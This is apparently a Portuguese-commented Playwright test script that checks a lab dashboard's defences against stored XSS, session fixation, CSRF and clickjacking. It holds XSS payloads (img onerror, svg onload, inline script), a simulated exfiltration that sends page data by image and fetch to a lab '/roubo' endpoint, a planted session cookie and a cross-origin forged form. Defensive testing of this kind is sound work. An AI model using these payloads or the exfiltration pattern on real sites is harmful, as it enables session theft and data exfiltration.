"""XSS armazenado e fluxos de sessão num browser real (Chromium do Playwright).

Corre no contentor lab-browser, na rede edge, contra https://perimetro.lab.invalid
(Caddy + BFF + painel), com o IdP do laboratório. Prova no browser o que os testes de
HTTP não provam:

XSS armazenado
- payloads guardados por três vias chegam ao painel: nome da organização (operador),
  email do utilizador (claim do IdP, que num IdP real o utilizador edita) e o que um
  admin escreve nos formulários de domínio e de alertas;
- cada payload aparece como TEXTO (o React escapa) e o DOM não ganha elementos
  injetados (img[src=x], svg[onload], script inline); nenhum JavaScript dos payloads
  corre (window.__xss nunca definido, nenhum diálogo);
- se algo chegasse ao DOM por outro caminho: os Trusted Types recusam innerHTML com
  texto e handlers inline, e a CSP real bloqueia a exfiltração (imagem e fetch).

Sessão
- cookie __Host-, HttpOnly, Secure, SameSite=Strict, invisível para document.cookie;
- fixação: um cookie de sessão plantado antes do login é substituído;
- logout no painel invalida a sessão no servidor (o cookie antigo repetido dá 401);
- um formulário de outra origem (CSRF) não termina a sessão nem chega à API;
- o painel não pode ser posto numa iframe de outra origem (clickjacking).
"""

from __future__ import annotations

import json
import sys
from typing import Any

from playwright.sync_api import Browser, BrowserContext, Page, sync_playwright

SITE = "https://perimetro.lab.invalid"
IDP = "https://idp.lab.invalid"
SESSION = "__Host-perimetro_sessao"
XSS_EMAIL = '"><img src=x onerror="window.__xss=1">@lab.invalid'
XSS_ORGS = (
    '<img src=x onerror="window.__xss=1">',
    '<svg onload="window.__xss=2"></svg><script>window.__xss=3</script>',
)
FORM_PAYLOADS = {
    "domínio": '<img src=x onerror="window.__xss=4">.pt',
    "webhook": 'https://recetor.lab.invalid/"><img src=x onerror="window.__xss=5">',
    "email": '"<svg onload=window.__xss=6>"@lab.invalid',
}
INJECTED = 'img[src="x"], svg[onload], [onerror], [onload], script:not([src])'

failures: list[str] = []


def check(cond: bool, what: str) -> None:
    print(("ok    " if cond else "FALHA ") + what, flush=True)
    if not cond:
        failures.append(what)


def new_context(browser: Browser, user: str) -> BrowserContext:
    # CA do laboratório não está no NSS do Chromium: aceitar só aqui, no contentor de teste.
    ctx = browser.new_context(ignore_https_errors=True)
    ctx.add_cookies([{"name": "lab_user", "value": user, "url": IDP}])
    # Antes de qualquer script da página: regista diálogos e violações de CSP.
    ctx.add_init_script(
        "window.__csp = [];"
        "document.addEventListener('securitypolicyviolation',"
        " e => window.__csp.push(e.violatedDirective + ' ' + e.blockedURI));"
    )
    return ctx


# Todas as secções do painel mostram dados que um atacante pode influenciar.
TABS = ("Visão geral", "Achados", "Ativos", "Conformidade", "Scans", "Domínios", "Alertas")


def login(page: Page) -> None:
    page.goto(f"{SITE}/")
    page.get_by_role("link", name="Entrar").first.click()
    page.wait_for_url(f"{SITE}/**")
    page.get_by_role("button", name="Terminar sessão").wait_for(timeout=15000)


def injected(page: Page) -> int:
    return int(page.evaluate(f"document.querySelectorAll({json.dumps(INJECTED)}).length"))


def ran(page: Page) -> Any:
    return page.evaluate("window.__xss")


def stored_xss(browser: Browser) -> None:
    ctx = new_context(browser, "xss-a")
    page = ctx.new_page()
    dialogs: list[str] = []
    page.on("dialog", lambda d: (dialogs.append(d.message), d.dismiss()))
    login(page)
    header = page.locator("aside.rail").inner_text()
    check(XSS_EMAIL in header, "email com payload do IdP mostrado como texto")
    options = page.locator("aside.rail select option").all_inner_texts()
    check(
        all(name in options for name in XSS_ORGS),
        f"nomes de organização com payload mostrados como texto ({len(options)} opções)",
    )
    for value in page.locator("aside.rail select option").evaluate_all(
        "els => els.map(e => e.value)"
    ):
        page.locator("aside.rail select").select_option(value)
        for tab in TABS:
            page.get_by_role("button", name=tab, exact=True).click()
            page.wait_for_timeout(400)
    # Formulários: o que um admin malicioso escreve no painel.
    page.get_by_role("button", name="Domínios", exact=True).click()
    page.get_by_label("Novo domínio").fill(FORM_PAYLOADS["domínio"])
    page.get_by_role("button", name="Registar").click()
    page.wait_for_timeout(800)
    page.get_by_role("button", name="Alertas", exact=True).click()
    for kind in ("webhook", "email"):
        page.get_by_label("Tipo").select_option(kind)
        page.get_by_label("Destino").fill(FORM_PAYLOADS[kind])
        page.get_by_role("button", name="Adicionar").click()
        page.wait_for_timeout(800)
    page.reload()
    page.get_by_role("button", name="Terminar sessão").wait_for()
    for tab in TABS:
        page.get_by_role("button", name=tab, exact=True).click()
        page.wait_for_timeout(400)
        check(injected(page) == 0, f"{tab}: nenhum elemento injetado no DOM")
    check(ran(page) is None, f"nenhum payload executou (window.__xss = {ran(page)!r})")
    check(dialogs == [], f"nenhum diálogo aberto ({dialogs})")
    csp = page.evaluate("window.__csp")
    print(f"      violações de CSP durante a navegação: {csp}")

    # Defesa em profundidade, se um payload chegasse ao DOM por outro caminho:
    tt = page.evaluate(
        "() => { try { document.body.innerHTML += '<img src=x onerror=window.__xss=8>';"
        " return 'aceite'; } catch (e) { return e.name; } }"
    )
    check(tt == "TypeError", f"Trusted Types recusam innerHTML com texto ({tt})")
    handler = page.evaluate(
        "() => { try { document.createElement('img').setAttribute('onerror', 'window.__xss=9');"
        " return 'aceite'; } catch (e) { return e.name; } }"
    )
    check(handler == "TypeError", f"Trusted Types recusam handlers inline ({handler})")
    # Exfiltração: mesmo com JavaScript a correr, a CSP impede enviar dados para fora.
    page.evaluate(
        "() => { const i = document.createElement('img');"
        f" i.src = '{IDP}/roubo?c=' + document.title; document.body.append(i);"
        f" fetch('{IDP}/roubo', {{method: 'POST', body: 'x'}}).catch(() => {{}}); }}"
    )
    page.wait_for_timeout(1000)
    blocked = page.evaluate("window.__csp")
    check(
        any(v.startswith("img-src") for v in blocked)
        and any(v.startswith("connect-src") for v in blocked),
        f"CSP real bloqueia a exfiltração por imagem e por fetch ({blocked[-2:]})",
    )
    ctx.close()


def session_flows(browser: Browser) -> None:
    ctx = new_context(browser, "admin-a")
    # Fixação: um cookie de sessão plantado antes do login tem de ser substituído.
    ctx.add_cookies(
        [{"name": SESSION, "value": "plantado-pelo-atacante", "url": SITE, "secure": True}]
    )
    page = ctx.new_page()
    login(page)
    cookies = {c["name"]: c for c in ctx.cookies(SITE)}
    sess = cookies.get(SESSION)
    check(
        sess is not None and sess["value"] != "plantado-pelo-atacante",
        "fixação: cookie plantado substituído no login",
    )
    assert sess is not None
    check(
        sess["httpOnly"]
        and sess["secure"]
        and sess["sameSite"] == "Strict"
        and sess["path"] == "/",
        "cookie de sessão HttpOnly, Secure, SameSite=Strict, Path=/",
    )
    check(SESSION not in page.evaluate("document.cookie"), "sessão invisível para document.cookie")
    old = sess["value"]

    # CSRF de outra origem: formulário na origem do IdP que faz POST ao logout e à API.
    other = ctx.new_page()
    other.goto(f"{IDP}/realms/lab/.well-known/openid-configuration")
    other.evaluate(
        f"""() => {{
          for (const action of ['{SITE}/auth/logout', '{SITE}/api/v1/orgs']) {{
            const f = document.createElement('form');
            f.method = 'POST'; f.action = action; f.target = '_blank';
            document.body.append(f); f.submit();
          }}
        }}"""
    )
    other.wait_for_timeout(1500)
    me = page.request.get(f"{SITE}/api/v1/me", headers={"Sec-Fetch-Site": "same-origin"})
    check(me.status == 200, f"POST de outra origem não terminou a sessão (/api/v1/me {me.status})")

    # Clickjacking: a iframe de outra origem não carrega o painel.
    other.set_content(f'<iframe id="f" src="{SITE}/"></iframe>')
    other.wait_for_timeout(1500)
    frame = other.frame_locator("#f").locator("#raiz")
    check(frame.count() == 0, "painel recusa ser carregado numa iframe de outra origem")

    # Logout no painel: o servidor esquece a sessão; repetir o cookie antigo dá 401.
    page.get_by_role("button", name="Terminar sessão").click()
    page.wait_for_timeout(1500)
    check(SESSION not in {c["name"] for c in ctx.cookies(SITE)}, "logout apaga o cookie no browser")
    ctx.close()
    replay = browser.new_context(ignore_https_errors=True)
    replay.add_cookies([{"name": SESSION, "value": old, "url": SITE, "secure": True}])
    r = replay.request.get(f"{SITE}/api/v1/me", headers={"Sec-Fetch-Site": "same-origin"})
    check(r.status == 401, f"cookie antigo repetido depois do logout dá 401 ({r.status})")
    replay.close()


def main() -> int:
    with sync_playwright() as pw:
        # Sem a sandbox do Chromium: o contentor corre sem capacidades (cap_drop ALL).
        browser = pw.chromium.launch(args=["--no-sandbox"])
        try:
            stored_xss(browser)
            session_flows(browser)
        finally:
            browser.close()
    print("RESULTADO:", "FALHA" if failures else "OK", flush=True)
    return 1 if failures else 0


if __name__ == "__main__":
    sys.exit(main())
